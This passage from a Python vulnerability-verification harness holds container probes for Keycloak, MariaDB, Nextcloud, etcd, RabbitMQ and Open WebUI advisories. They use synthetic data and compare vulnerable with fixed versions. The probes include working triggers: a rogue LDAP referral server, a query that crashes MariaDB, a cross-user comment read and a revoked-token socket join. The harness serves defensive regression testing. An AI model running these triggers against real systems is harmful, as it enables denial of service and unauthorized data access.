            "email": str(data.get("memberEmail") or ""),
            "password": str(data.get("userPassword") or ""),
        },
        "timeoutSeconds": 20,
        "maxBodyBytes": 65536,
    }
    missing = [
        key
        for key, value in (
            ("ownerUser.nickname", payload["ownerUser"]["nickname"]),
            ("ownerUser.email", payload["ownerUser"]["email"]),
            ("memberUser.nickname", payload["memberUser"]["nickname"]),
            ("memberUser.email", payload["memberUser"]["email"]),
            ("userPassword", payload["memberUser"]["password"]),
        )
        if not value
    ]
    if missing:
        raise ExecutorFailure(f"fixture.data is missing: {missing}")
    result = run_container_probe(
        context, context.runtime.get("project", ""), "ragflow", RAGFLOW_TENANT_IDOR_PROBE, payload
    )
    if "error" in result:
        raise ExecutorFailure(str(result["error"]))
    return ExecutionResult(
        observables={
            "cross_tenant_add_accepted": "true" if result["crossTenantAddAccepted"] else "false",
        },
        notes=(
            f"tenant API answered code={result.get('responseCode')}: {result.get('responseMessage')}",
            f"synthetic invitation cleanup: {result.get('cleanupReport')}",
        ),
        scenario_state_removed=not bool(result["crossTenantAddAccepted"])
        or "revoke=200" in str(result.get("cleanupReport")),
    )


# Runs inside the integration container. Two listeners are started: a
# minimal BER-speaking LDAP directory that answers anonymous binds and
# returns a search result with resultCode 10 (referral) whose URL uses the
# http scheme, and an HTTP listener at that referral target. The probe
# provisions an LDAP user-federation component on the deployed Keycloak
# realm through the Admin API and triggers a full sync, which makes the
# server search the directory. On vulnerable 26.4.5 JNDI contacts the
# non-LDAP referral URL (the object-injection path the advisory
# describes); fixed 26.4.6 installs an ObjectFactoryBuilder that rejects
# non-LDAP referrals with a CommunicationException, so the target is
# never contacted. The federation component is deleted before returning.
KEYCLOAK_LDAP_REFERRAL_PROBE = r"""
import json
import os
import socket
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
referral_hits = []
stop = threading.Event()


def encode_tlv(tag: int, content: bytes) -> bytes:
    if len(content) < 128:
        return bytes([tag, len(content)]) + content
    length_bytes = len(content).to_bytes((len(content).bit_length() + 7) // 8, "big")
    return bytes([tag, 0x80 | len(length_bytes)]) + length_bytes + content


def ldap_message(message_id: int, op: bytes) -> bytes:
    return encode_tlv(0x30, encode_tlv(0x02, message_id.to_bytes(1, "big")) + op)


BIND_RESPONSE = encode_tlv(0x61, encode_tlv(0x0A, b"\x00") + encode_tlv(0x04, b"") + encode_tlv(0x04, b""))
EXTENDED_RESPONSE = encode_tlv(0x78, encode_tlv(0x0A, b"\x00") + encode_tlv(0x04, b"") + encode_tlv(0x04, b""))
REFERRAL_URL = (
    "ldap://" + spec["referralHost"] + ":" + str(spec["referralPort"]) + "/" + spec["usersDn"]
).encode()
# SearchResultDone: resultCode 10 (referral) + referral [3] sequence of URIs
SEARCH_DONE_REFERRAL = encode_tlv(
    0x65,
    encode_tlv(0x0A, b"\x0a")
    + encode_tlv(0x04, b"")
    + encode_tlv(0x04, b"")
    + encode_tlv(0xA3, encode_tlv(0x04, REFERRAL_URL)),
)


def read_ldap_message(conn) -> tuple[int, bytes] | None:
    header = b""
    while len(header) < 2:
        chunk = conn.recv(2 - len(header))
        if not chunk:
            return None
        header += chunk
    tag, first = header[0], header[1]
    length, extra = (first & 0x7F, 0) if first < 0x80 else (int.from_bytes(conn.recv(first & 0x7F), "big"), first & 0x7F)
    payload = b""
    while len(payload) < length:
        chunk = conn.recv(length - len(payload))
        if not chunk:
            return None
        payload += chunk
    return tag, payload


def ldap_listener():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(("0.0.0.0", int(spec["ldapPort"])))
    server.listen(8)
    server.settimeout(0.5)
    while not stop.is_set():
        try:
            conn, _ = server.accept()
        except socket.timeout:
            continue
        conn.settimeout(5)
        message_id = 0
        try:
            while not stop.is_set():
                message = read_ldap_message(conn)
                if message is None:
                    break
                message_id += 1
                tag = message[0]
                if tag == 0x60:  # bind request
                    conn.sendall(ldap_message(message_id, BIND_RESPONSE))
                elif tag == 0x77:  # extended request (StartTLS etc.)
                    conn.sendall(ldap_message(message_id, EXTENDED_RESPONSE))
                elif tag == 0x42:  # unbind
                    break
                elif tag == 0x63:  # search request
                    conn.sendall(ldap_message(message_id, SEARCH_DONE_REFERRAL))
                # anything else: ignore and keep the session
        except (OSError, ValueError):
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass
    server.close()


def http_listener():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(("0.0.0.0", int(spec["referralPort"])))
    server.listen(8)
    server.settimeout(0.5)
    while not stop.is_set():
        try:
            conn, _ = server.accept()
        except socket.timeout:
            continue
        referral_hits.append(conn.getpeername()[0])
        try:
            conn.recv(2048)
            conn.sendall(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
        except OSError:
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass
    server.close()


threading.Thread(target=ldap_listener, daemon=True).start()
threading.Thread(target=http_listener, daemon=True).start()


def admin_token():
    body = urllib.parse.urlencode(
        {
            "grant_type": "password",
            "client_id": "admin-cli",
            "username": spec["adminUser"],
            "password": spec["adminPassword"],
        }
    ).encode()
    request = urllib.request.Request(
        spec["keycloakUrl"] + "/realms/master/protocol/openid-connect/token", data=body
    )
    with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
        return json.loads(response.read())["access_token"]


def admin_call(token, method, path, data=None):
    request = urllib.request.Request(
        spec["keycloakUrl"] + path,
        data=json.dumps(data).encode() if data is not None else None,
        method=method,
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + token},
    )
    try:
        with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
            return response.status, response.headers.get("Location", ""), response.read(512).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, "", error.read(400).decode("utf-8", "replace")


token = admin_token()
realm = spec["realm"]
component = {
    "name": spec["componentName"],
    "providerId": "ldap",
    "providerType": "org.keycloak.storage.UserStorageProvider",
    "config": {
        "enabled": ["true"],
        "priority": ["0"],
        "connectionUrl": ["ldap://integration:" + str(spec["ldapPort"])],
        "bindType": ["none"],
        "usersDn": ["dc=oa,dc=lab"],
        "usernameLDAPAttribute": ["uid"],
        "rdnLDAPAttribute": ["uid"],
        "uuidLDAPAttribute": ["entryUUID"],
        "userObjectClasses": ["inetOrgPerson, organizationalPerson, uidObject, person, top"],
        "searchScope": ["1"],
        "vendor": ["other"],
        "editMode": ["READ_ONLY"],
        "pagination": ["false"],
        "syncRegistrations": ["false"],
        # The advisory's precondition: an operator has configured referrals
        # to be followed. On 26.4.5 JNDI then contacts the non-LDAP referral
        # URL; 26.4.6 filters it via the ObjectFactoryBuilder regardless.
        "referral": ["follow"],
    },
}
status, location, body = admin_call(token, "POST", "/admin/realms/" + realm + "/components", component)
component_id = location.rsplit("/", 1)[-1] if status == 201 else ""
try:
    if not component_id:
        raise SystemExit(
            json.dumps({"componentCreated": False, "status": status, "body": body[:200]})
        )
    time.sleep(2)
    sync_status, _, sync_body = admin_call(
        token,
        "POST",
        "/admin/realms/"
        + realm
        + "/user-storage/"
        + component_id
        + "/sync?action=triggerFullSync",
    )
    if sync_status != 200:
        users_status, _, users_body = admin_call(
            token, "GET", "/admin/realms/" + realm + "/users?search=oa-lab&max=5"
        )
        raise SystemExit(
            json.dumps(
                {
                    "componentCreated": True,
                    "componentId": component_id,
                    "syncStatus": sync_status,
                    "syncBody": sync_body[:300],
                    "usersStatus": users_status,
                    "usersBody": users_body[:400],
                }
            )
        )
    deadline = time.time() + spec["observeSeconds"]
    while time.time() < deadline and not referral_hits:
        time.sleep(0.5)
finally:
    if component_id:
        admin_call(token, "DELETE", "/admin/realms/" + realm + "/components/" + component_id)
stop.set()
time.sleep(1)

print(
    json.dumps(
        {
            "componentCreated": bool(component_id),
            "syncStatus": sync_status if "sync_status" in dir() else None,
            "referralContacted": bool(referral_hits),
            "referralSources": ",".join(sorted(set(referral_hits)))[:120],
        }
    )
)
"""


@register("keycloak_ldap_referral_v1", operations=("probe_referral",))
def keycloak_ldap_referral(context: ExecutionContext) -> ExecutionResult:
    """CVE-2025-13467: non-LDAP referrals must be filtered, not contacted."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    stack_env = context.runtime.get("stackEnv", "")
    payload = {
        "keycloakUrl": "http://keycloak:8080",
        "realm": str(data.get("realm") or "oa"),
        "componentName": str(data.get("componentName") or "oa-lab-ldap-referral"),
        "adminUser": str(data.get("adminUser") or "admin"),
        "adminPassword": stack_env_value(stack_env, "OA_KEYCLOAK_ADMIN_PASSWORD"),
        "ldapPort": int(data.get("ldapPort") or 13890),
        "referralPort": int(data.get("referralPort") or 18943),
        "referralHost": str(data.get("referralHost") or "integration"),
        "usersDn": "dc=oa,dc=lab",
        "observeSeconds": int(data.get("observeSeconds") or 12),
        "timeoutSeconds": 20,
    }
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        KEYCLOAK_LDAP_REFERRAL_PROBE,
        payload,
    )
    if not result.get("componentCreated"):
        raise ExecutorFailure(f"federation component creation failed: {result.get('body')}")
    return ExecutionResult(
        observables={
            "non_ldap_referral_contacted": "true" if result["referralContacted"] else "false",
        },
        notes=(
            f"federation sync answered with status {result.get('syncStatus')}",
            f"referral target contacted from: {result.get('referralSources') or 'nobody'}",
        ),
        scenario_state_removed=True,
    )


# Runs inside the integration container (which carries pymysql) and speaks
# to the deployed mariadb over the product port. Builds a disposable
# synthetic schema, then executes the MDEV-29362 trigger query (constant
# subquery as the left operand of an IN subquery under
# condition_pushdown_from_having=on). The vulnerable 10.11.6 server dies
# with signal 11 inside subselect_single_select_engine::exec, dropping the
# client connection; the container restart policy brings the server back and
# the probe polls until it accepts connections again. The fixed 10.11.7
# server answers the query normally with no crash. The synthetic database is
# dropped before returning.
MARIADB_CRASH_PROBE = r"""
import json
import os
import time

import pymysql

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])


def connect(with_database: bool):
    import pymysql.constants as pymysql_constants

    return pymysql.connect(
        host=spec["dbHost"],
        port=3306,
        user="root",
        password=spec["rootPassword"],
        client_flag=pymysql_constants.CLIENT.MULTI_STATEMENTS,
        **({"database": "oalab"} if with_database else {}),
        connect_timeout=10,
        read_timeout=spec["queryTimeoutSeconds"],
        write_timeout=spec["queryTimeoutSeconds"],
    )


def client(sql: str, with_database: bool = False):
    # Run one statement set; returns (ok, error_excerpt).
    try:
        connection = connect(with_database)
    except pymysql.err.OperationalError as exc:
        return False, "connect: " + str(exc)[:160]
    try:
        with connection.cursor() as cursor:
            cursor.execute(sql)
            cursor.fetchall()
        return True, ""
    except pymysql.err.OperationalError as exc:
        return False, str(exc)[:160]
    except pymysql.err.MySQLError as exc:
        return True, str(exc)[:160]
    finally:
        connection.close()


setup = (
    "DROP DATABASE IF EXISTS oalab;"
    "CREATE DATABASE oalab;"
    "USE oalab;"
    "CREATE TABLE t1 (a int) ENGINE=MyISAM;"
    "INSERT INTO t1 VALUES (15), (1), (2);"
    "CREATE TABLE t2 (b int) ENGINE=MyISAM;"
    "INSERT INTO t2 VALUES (15), (1);"
    "CREATE TABLE t3 (c int) ENGINE=MyISAM;"
    "INSERT INTO t3 VALUES (15), (1);"
)
setup_ok, setup_err = client(setup)
if not setup_ok:
    print(json.dumps({"setupFailed": True, "setupError": setup_err[:200]}))
    raise SystemExit(0)

client("SET optimizer_switch='condition_pushdown_from_having=on'", True)
trigger = (
    "SELECT a FROM t1 GROUP BY a "
    "HAVING a = ( (SELECT b FROM t2 where b=1) IN (SELECT c FROM t3)  ) + 1;"
)
trigger_ok, trigger_err = client(trigger, True)
# 1046 (no database) would mean our own session setup regressed, not a crash;
# a real crash surfaces as 2013 / server has gone away.
server_lost_connection = not trigger_ok and "1046" not in trigger_err

recovered = False
recover_deadline = time.time() + spec["recoverTimeoutSeconds"]
while time.time() < recover_deadline:
    ok, _ = client("SELECT 1", True)
    if ok:
        recovered = True
        break
    time.sleep(5)

cleanup_report = "skipped"
if recovered:
    cleanup_ok, cleanup_err = client("DROP DATABASE IF EXISTS oalab", False)
    cleanup_report = "drop=" + str(cleanup_ok) + ("" if cleanup_ok else " " + cleanup_err[:120])

print(
    json.dumps(
        {
            "setupFailed": False,
            "serverLostConnection": server_lost_connection,
            "serverRecovered": recovered,
            "triggerError": trigger_err[:200],
            "cleanupReport": cleanup_report,
        }
    )
)
"""


@register("mariadb_constant_subquery_crash_v1", operations=("crash_diagnostic",))
def mariadb_constant_subquery_crash(context: ExecutionContext) -> ExecutionResult:
    """MDEV-29362: constant subquery on the left of IN must not crash the server."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    stack_env = context.runtime.get("stackEnv", "")
    payload = {
        "dbHost": "mariadb",
        "rootPassword": stack_env_value(stack_env, "OA_DB_ROOT_PASSWORD"),
        "recoverTimeoutSeconds": int(data.get("recoverTimeoutSeconds") or 150),
        "queryTimeoutSeconds": 30,
    }
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        MARIADB_CRASH_PROBE,
        payload,
    )
    if result.get("setupFailed"):
        raise ExecutorFailure(f"synthetic schema setup failed: {result.get('setupError')}")
    return ExecutionResult(
        observables={
            "server_lost_connection": "true" if result["serverLostConnection"] else "false",
            "server_recovered": "true" if result["serverRecovered"] else "false",
        },
        notes=(
            f"trigger error excerpt: {result.get('triggerError')}",
            f"synthetic schema cleanup: {result.get('cleanupReport')}",
        ),
        scenario_state_removed=bool(result.get("serverRecovered")),
    )



# Runs inside the integration container against the deployed Nextcloud DAV
# API. Admin-provisions two synthetic users; user A uploads a file and adds
# a comment carrying a harmless marker; user B then walks the DAV comment
# collection of A's file. The vulnerable EntityCollection resolves child
# comments without checking the comment's object type and id, so B sees the
# comment of a file B cannot access; the fixed collection answers 404. All
# synthetic users and the file are deleted before returning.
NEXTCLOUD_DAV_COMMENT_PROBE = r"""
import base64
import json
import os
import re
import time
import urllib.error
import urllib.parse
import urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
BASE = spec["baseUrl"]
USER_A = spec["userA"]
USER_B = spec["userB"]
PASSWORD = spec["userPassword"]
MARKER = spec["commentMarker"]


def token_of(user, password):
    return base64.b64encode((user + ":" + password).encode()).decode()


def request(method, url, *, auth=None, data=None, headers=None, is_json=True):
    body = None
    final_headers = dict(headers or {})
    if data is not None:
        if is_json:
            body = json.dumps(data).encode()
            final_headers.setdefault("Content-Type", "application/json")
        else:
            body = data
    request = urllib.request.Request(url, data=body, method=method, headers=final_headers)
    if auth:
        request.add_header("Authorization", "Basic " + token_of(auth[0], auth[1]))
    try:
        with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
            return response.status, response.read(spec["maxBodyBytes"]).decode("utf-8", "replace"), response.headers
    except urllib.error.HTTPError as error:
        return error.code, error.read(spec["maxBodyBytes"]).decode("utf-8", "replace"), error.headers


def provision_user(user_id):
    body = urllib.parse.urlencode({"userid": user_id, "password": PASSWORD}).encode()
    request = urllib.request.Request(
        BASE + "/ocs/v2.php/cloud/users?format=json",
        data=body,
        method="POST",
        headers={
            "OCS-APIRequest": "true",
            "Content-Type": "application/x-www-form-urlencoded",
            "Authorization": "Basic " + token_of(spec["adminUser"], spec["adminPassword"]),
        },
    )
    try:
        with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
            return response.status
    except urllib.error.HTTPError as error:
        return error.code


def delete_user(user_id):
    request = urllib.request.Request(
        BASE + "/ocs/v2.php/cloud/users/" + user_id + "?format=json",
        method="DELETE",
        headers={
            "OCS-APIRequest": "true",
            "Authorization": "Basic " + token_of(spec["adminUser"], spec["adminPassword"]),
        },
    )
    try:
        with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
            return response.status
    except urllib.error.HTTPError as error:
        return error.code


provision_user(USER_A)
provision_user(USER_B)
time.sleep(1)

auth_a = (USER_A, PASSWORD)
auth_b = (USER_B, PASSWORD)

propfind_body = (
    '<?xml version="1.0"?>'
    '<d:propfind xmlns:d="DAV:" xmlns:oc="http://owncloud.org/ns">'
    "<d:prop><oc:fileid/></d:prop></d:propfind>"
)


def upload_file(user, name):
    status, _, _ = request(
        "PUT",
        BASE + "/remote.php/dav/files/" + user + "/" + name,
        auth=(user, PASSWORD),
        data=b"synthetic lab document\n",
        is_json=False,
        headers={"Content-Type": "text/plain"},
    )
    if status not in (200, 201, 204):
        return None, None
    status, body, _ = request(
        "PROPFIND",
        BASE + "/remote.php/dav/files/" + user + "/" + name,
        auth=(user, PASSWORD),
        data=propfind_body.encode(),
        is_json=False,
        headers={"Content-Type": "application/xml", "Depth": "0"},
    )
    match = re.search(r"<[^>]*fileid[^>]*>\s*(\d+)\s*</", body)
    file_id = match.group(1) if match else ""
    return file_id or None, status


def add_comment(user, file_id, message):
    status, _, headers = request(
        "POST",
        BASE + "/remote.php/dav/comments/files/" + file_id,
        auth=(user, PASSWORD),
        data={"actorType": "users", "actorId": user, "message": message, "verb": "comment"},
    )
    comment_id = ""
    if status in (200, 201):
        location = (headers.get("Content-Location", "") or "").rstrip("/")
        comment_id = location.rsplit("/", 1)[-1]
    return comment_id, status


file_a_id, file_a_status = upload_file(USER_A, "oalab-doc-a.txt")
comment_a_id, comment_a_status = add_comment(USER_A, file_a_id, MARKER)
file_b_id, file_b_status = upload_file(USER_B, "oalab-doc-b.txt")
comment_b_id, comment_b_status = add_comment(USER_B, file_b_id, "b-side synthetic comment")

ready = all([file_a_id, comment_a_id, file_b_id, comment_b_id])
if not ready:
    print(
        json.dumps(
            {
                "ready": False,
                "fileAStatus": file_a_status,
                "commentAStatus": comment_a_status,
                "fileBStatus": file_b_status,
                "commentBStatus": comment_b_status,
            }
        )
    )
    raise SystemExit(0)

# The discriminator: A's comment id requested inside B's own collection. The
# vulnerable EntityCollection resolves comment ids globally and returns A's
# comment content to B; the fixed collection verifies the comment's object id
# and answers 404.
status, cross_body, _ = request(
    "GET",
    BASE + "/remote.php/dav/comments/files/" + file_b_id + "/" + comment_a_id,
    auth=auth_b,
)
cross_visible = status == 200

delete_report = []
for user, name in ((USER_A, "oalab-doc-a.txt"), (USER_B, "oalab-doc-b.txt")):
    delete_status, _, _ = request(
        "DELETE",
        BASE + "/remote.php/dav/files/" + user + "/" + name,
        auth=(user, PASSWORD),
        is_json=False,
    )
    delete_report.append(name + "=" + str(delete_status))
for user_id in (USER_B, USER_A):
    delete_report.append(user_id + "=" + str(delete_user(user_id)))

print(
    json.dumps(
        {
            "ready": True,
            "crossUserCommentVisible": cross_visible,
            "crossStatus": status,
            "cleanupReport": "; ".join(delete_report)[:260],
        }
    )
)
"""


@register("nextcloud_dav_comment_scope_v1", operations=("cross_user_comment_read",))
def nextcloud_dav_comment_scope(context):
    """CVE-2026-45810: DAV comment collections must scope to the requesting user."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    stack_env = context.runtime.get("stackEnv", "")
    payload = {
        "baseUrl": "http://nextcloud:80",
        "adminUser": str(data.get("adminUser") or "admin"),
        "adminPassword": stack_env_value(stack_env, "OA_NEXTCLOUD_ADMIN_PASSWORD"),
        "userA": str(data.get("userA") or ""),
        "userB": str(data.get("userB") or ""),
        "userPassword": str(data.get("userPassword") or ""),
        "commentMarker": str(data.get("commentMarker") or "OA-LAB-COMMENT-MARKER"),
        "timeoutSeconds": 20,
        "maxBodyBytes": 262144,
    }
    missing = [key for key in ("userA", "userB", "userPassword") if not payload[key]]
    if missing:
        raise ExecutorFailure(f"fixture.data is missing: {missing}")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        NEXTCLOUD_DAV_COMMENT_PROBE,
        payload,
    )
    if not result.get("ready"):
        raise ExecutorFailure(
            f"synthetic setup incomplete: fileA={result.get('fileAStatus')} "
            f"commentA={result.get('commentAStatus')} fileB={result.get('fileBStatus')} "
            f"commentB={result.get('commentBStatus')}"
        )
    return ExecutionResult(
        observables={
            "cross_user_comment_visible": "true" if result["crossUserCommentVisible"] else "false",
        },
        notes=(
            f"user B cross-collection GET answered with status {result.get('crossStatus')}",
            f"synthetic cleanup: {result.get('cleanupReport')}",
        ),
        scenario_state_removed="=200" in str(result.get("cleanupReport")),
    )



# Runs inside the integration container over the etcd v3 HTTP gateway: a
# functional preflight (put + range round trip) proving the deployed server
# is live and serving. The channel-discriminating observation itself is the
# runner-side etcd-data-dir-permissions diagnostic.
ETCD_KV_PROBE = r"""
import base64
import json
import os
import urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])


def v3(path, data):
    request = urllib.request.Request(
        spec["baseUrl"] + path,
        data=json.dumps(data).encode(),
        method="POST",
        headers={"Content-Type": "application/json"},
    )
    with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
        return json.loads(response.read(spec["maxBodyBytes"]).decode("utf-8", "replace"))


key = base64.b64encode(b"oa-lab-probe-key").decode()
value = base64.b64encode(b"oa-lab-probe-value").decode()
v3("/v3/kv/put", {"key": key, "value": value})
result = v3("/v3/kv/range", {"key": key, "range_end": ""})
decoded = base64.b64decode(result["kvs"][0]["value"]).decode()
print(json.dumps({"roundTrip": decoded == "oa-lab-probe-value"}))
"""


@register("etcd_data_dir_permissions_v1", operations=("kv_preflight",))
def etcd_data_dir_permissions(context):
    """CVE-2020-15113 preflight: the deployed etcd serves the v3 API."""
    context.check_deadline()
    payload = {
        "baseUrl": "http://etcd:2379",
        "timeoutSeconds": 15,
        "maxBodyBytes": 65536,
    }
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        ETCD_KV_PROBE,
        payload,
    )
    if not result.get("roundTrip"):
        raise ExecutorFailure("etcd v3 put/range round trip failed")
    return ExecutionResult(
        observables={"kv_round_trip": "true"},
        notes=("v3 gateway put/range round trip succeeded",),
        scenario_state_removed=True,
    )



# Runs inside the integration container. Fetches the unauthenticated
# management login page of the deployed rabbitmq (OAuth2 enabled) and
# checks the bootstrap script reference emitted by the server: the
# vulnerable 4.2.8 renders the relative path `js/oidc-oauth/bootstrap.js`
# (the exact line the CVE-2026-67410 fix changes), while the fixed 4.2.9
# renders it with a leading slash. The unauthenticated bootstrap endpoint
# itself is probed as corroborating evidence.
RABBITMQ_OAUTH_BOOTSTRAP_PROBE = r"""
import json
import os
import re
import urllib.error
import urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


opener = urllib.request.build_opener(NoRedirect)


def get_keycloak_token(spec):
    import urllib.parse as uparse

    body = uparse.urlencode(
        {
            "grant_type": "password",
            "client_id": spec["oauthClientId"],
            "client_secret": spec["oauthClientSecret"],
            "username": spec["realmUser"],
            "password": spec["realmPassword"],
            "scope": "openid",
        }
    ).encode()
    request = urllib.request.Request(
        spec["keycloakTokenUrl"], data=body, method="POST",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    try:
        with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
            return response.status, response.read(spec["maxBodyBytes"]).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(200).decode("utf-8", "replace")


def get(path):
    request = urllib.request.Request(spec["baseUrl"] + path)
    try:
        with opener.open(request, timeout=spec["timeoutSeconds"]) as response:
            return response.status, response.read(spec["maxBodyBytes"]).decode("utf-8", "replace"), response.headers
    except urllib.error.HTTPError as error:
        return error.code, error.read(spec["maxBodyBytes"]).decode("utf-8", "replace"), error.headers


status, home_html, _ = get("/")
if status != 200:
    print(json.dumps({"homeStatus": status, "homeBody": home_html[:200]}))
    raise SystemExit(0)
match = re.search(r'src="([^"]*oidc-oauth/bootstrap\.js)"', home_html)
bootstrap_ref = match.group(1) if match else ""

js_status, oauth_js, _ = get("/js/oidc-oauth/bootstrap.js")
oauth_settings = ""
settings_match = re.search(r"set_oauth_settings\((\{.*?\})\)", oauth_js)
if settings_match:
    oauth_settings = settings_match.group(1)[:260]

# CVE-2026-67410: GET /api/login with an auth-mechanism parameter sets the
# mechanism cookie with Path taken verbatim from OAUTH2_BOOTSTRAP_PATH. On
# 4.2.8 the path is the relative `js/oidc-oauth/bootstrap.js`; 4.2.9 emits
# the absolute `/js/oidc-oauth/bootstrap.js`.
cookie_status, _, cookie_headers = get(
    "/login?preferred_auth_mechanism=oauth2%3A" + spec["resourceServerId"]
)
set_cookie = cookie_headers.get("Set-Cookie", "") if cookie_headers else ""
cookie_path = ""
for part in set_cookie.split(";"):
    candidate = part.strip()
    if candidate.lower().startswith("path="):
        cookie_path = candidate[5:]
        break
cookie_path_absolute = cookie_path.startswith("/")

# The authoritative differential: obtain a real access token from the
# deployed Keycloak (resource-owner password grant against the admitted
# oa-rabbitmq-management client and the alice realm user), then drive the
# product's token-to-cookie endpoint (/api/login) and read the Path
# attribute the server assigns to the access-token cookie.
token_status, token_body = get_keycloak_token(spec)
access_token = ""
if token_status == 200:
    try:
        access_token = json.loads(token_body).get("access_token", "")
    except json.JSONDecodeError:
        access_token = ""

login_cookie_path = ""
if access_token:
    import urllib.parse as uparse

    login_req = urllib.request.Request(
        spec["baseUrl"] + "/api/login",
        data=uparse.urlencode({"access_token": access_token}).encode(),
        method="POST",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    try:
        with urllib.request.urlopen(login_req, timeout=spec["timeoutSeconds"]) as response:
            set_cookies = response.headers.get_all("Set-Cookie") or []
    except urllib.error.HTTPError as error:
        set_cookies = error.headers.get_all("Set-Cookie") or []
    for sc in set_cookies:
        if sc.lower().startswith("access_token="):
            for part in sc.split(";"):
                p = part.strip()
                if p.lower().startswith("path="):
                    login_cookie_path = p[5:]
                    break

print(
    json.dumps(
        {
            "homeStatus": status,
            "bootstrapRef": bootstrap_ref,
            "bootstrapPathAbsolute": bootstrap_ref.startswith("/"),
            "bootstrapEndpointReachable": js_status == 200,
            "cookieStatus": cookie_status,
            "cookiePath": cookie_path,
            "cookiePathAbsolute": cookie_path_absolute,
            "loginCookiePath": login_cookie_path,
            "oauthSettings": oauth_settings,
        }
    )
)
"""


@register("rabbitmq_oauth_bootstrap_path_v1", operations=("probe_login_page",))
def rabbitmq_oauth_bootstrap_path(context):
    """CVE-2026-67410: the login page must reference the bootstrap script absolutely."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    stack_env = context.runtime.get("stackEnv", "")
    payload = {
        "baseUrl": "http://rabbitmq:15672",
        "resourceServerId": str(data.get("resourceServerId") or "oa-rabbitmq"),
        "keycloakTokenUrl": "http://keycloak:8080/realms/oa/protocol/openid-connect/token",
        "oauthClientId": str(data.get("oauthClientId") or "oa-rabbitmq-management"),
        "oauthClientSecret": stack_env_value(stack_env, "OA_RABBITMQ_OAUTH_CLIENT_SECRET"),
        "realmUser": str(data.get("realmUser") or ""),
        "realmPassword": str(data.get("realmPassword") or ""),
        "timeoutSeconds": 15,
        "maxBodyBytes": 524288,
    }
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        RABBITMQ_OAUTH_BOOTSTRAP_PROBE,
        payload,
    )
    if result.get("homeStatus") != 200:
        raise ExecutorFailure(f"management home page unavailable: {result.get('homeStatus')}")
    return ExecutionResult(
        observables={
            "bootstrap_path_absolute": "true" if result["bootstrapPathAbsolute"] else "false",
            "bootstrap_endpoint_unauthenticated": "true" if result["bootstrapEndpointReachable"] else "false",
            "cookie_path_absolute": "true" if result["cookiePathAbsolute"] else "false",
        },
        notes=(
            f"login page bootstrap reference: {result.get('bootstrapRef')}",
            f"mechanism cookie set-cookie path: {result.get('cookiePath') or 'not set'}",
            f"rendered oauth settings: {result.get('oauthSettings')}",
        ),
        scenario_state_removed=True,
    )



# Runs inside the open-webui container (python-socketio client and the redis
# client are both product dependencies available there). Signs a user in,
# revokes the session via sign-out, then connects to the product's socket
# endpoint with the revoked token and emits user-join. The vulnerable
# 0.9.6 socket handlers skip the token-revocation check, so the revoked
# session enters SESSION_POOL (observable in the open-webui:session_pool
# redis hash); the fixed 0.10.0 handlers run is_valid_token and drop the
# session. The synthetic user is deleted before returning.
OPEN_WEBUI_SOCKET_PROBE = r"""
import base64
import json
import os
import time
import urllib.error
import urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
BASE = spec["baseUrl"]
EMAIL = spec["userEmail"]
PASSWORD = spec["userPassword"]
USER_NAME = spec["userName"]
RESULT = {
    "signupStatus": None,
    "signinStatus": None,
    "verifyBeforeStatus": None,
    "verifyAfterStatus": None,
    "socketConnected": False,
    "connectError": "",
    "userJoinEmitted": False,
    "sessionPoolSize": None,
    "revokedSessionInPool": False,
}


def request(method, path, *, token=None, data=None):
    headers = {"Content-Type": "application/json"}
    body = None
    if data is not None:
        body = json.dumps(data).encode()
    if token:
        headers["Authorization"] = "Bearer " + token
    request = urllib.request.Request(BASE + path, data=body, method=method, headers=headers)
    try:
        with urllib.request.urlopen(request, timeout=spec["timeoutSeconds"]) as response:
            return response.status, response.read(spec["maxBodyBytes"]).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(spec["maxBodyBytes"]).decode("utf-8", "replace")


def emit_result():
    print(json.dumps(RESULT, sort_keys=True))


# 1. ensure the synthetic user exists (signup is a no-op error when present)
RESULT["signupStatus"], _ = request(
    "POST",
    "/api/v1/auths/signup",
    data={"name": USER_NAME, "email": EMAIL, "password": PASSWORD},
)

# 2. sign in
RESULT["signinStatus"], signin_body = request(
